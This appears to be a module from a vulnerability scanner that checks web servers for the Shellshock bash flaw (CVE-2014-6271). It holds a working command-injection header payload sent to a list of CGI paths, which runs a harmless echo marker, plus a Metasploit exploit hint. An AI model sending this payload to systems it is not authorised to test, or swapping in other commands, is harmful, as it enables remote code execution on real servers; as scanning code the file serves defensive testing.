"""Shellshock detection (CVE-2014-6271).

Probes common CGI endpoints with a crafted header that, on a vulnerable bash CGI
host, executes a command. We use a harmless echo-marker and look for it in the
response — no destructive payload. Only a short list of CGI paths is tried.
"""
from __future__ import annotations

from typing import Iterable

import httpx

from ...core.models import Confidence, Finding, Host, Severity
from ...core.registry import Check, register
from ._common import base_urls, client

_CGI_PATHS = [
    "/cgi-bin/status", "/cgi-bin/test.cgi", "/cgi-bin/test",
    "/cgi-bin/hello", "/cgi-bin/info.cgi", "/cgi-bin/admin.cgi",
    "/cgi-bin/php", "/cgi-bin/php5", "/cgi-sys/entropysearch.cgi",
]
_MARKER = "SPECTER-SHOCK-7421"
_PAYLOAD = f"() {{ :;}}; echo; echo; /bin/echo {_MARKER}"


@register
class Shellshock(Check):
    name = "shellshock"
    phase = "web"
    description = "Test CGI endpoints for the Shellshock bash vulnerability."

    def applies(self, host: Host) -> bool:
        return bool(base_urls(host))

    def run(self, host: Host) -> Iterable[Finding]:
        out: list[Finding] = []
        with client(self.config) as c:
            for url, port in base_urls(host):
                f = self._scan(host, url, port, c)
                if f:
                    out.append(f)
        return out

    def _scan(self, host, url, port, c: httpx.Client) -> Finding | None:
        headers = {"User-Agent": _PAYLOAD, "Referer": _PAYLOAD,
                   "Cookie": _PAYLOAD}
        for path in _CGI_PATHS:
            try:
                r = c.get(url + path, headers=headers)
            except httpx.HTTPError:
                continue
            if r.status_code == 404:
                continue
            if _MARKER in r.text:
                return Finding(
                    title="EXPLOITED: Shellshock remote command execution "
                          "(CVE-2014-6271)",
                    severity=Severity.CRITICAL, category="exploit",
                    target=host.address, port=port, service="http", cvss=9.8,
                    description="A CGI endpoint executed an injected command via the "
                                "Shellshock bash flaw. Full remote code execution.",
                    evidence=f"{url}{path} echoed marker via crafted header",
                    proof=f"Marker {_MARKER} returned by {path}",
                    remediation="Patch bash; retire vulnerable CGI.",
                    references=["CVE-2014-6271"],
                    exploit_hints=["msf: exploit/multi/http/apache_mod_cgi_bash_env_exec"],
                    exploited=True, confidence=Confidence.CONFIRMED, module=self.name,
                )
        return None
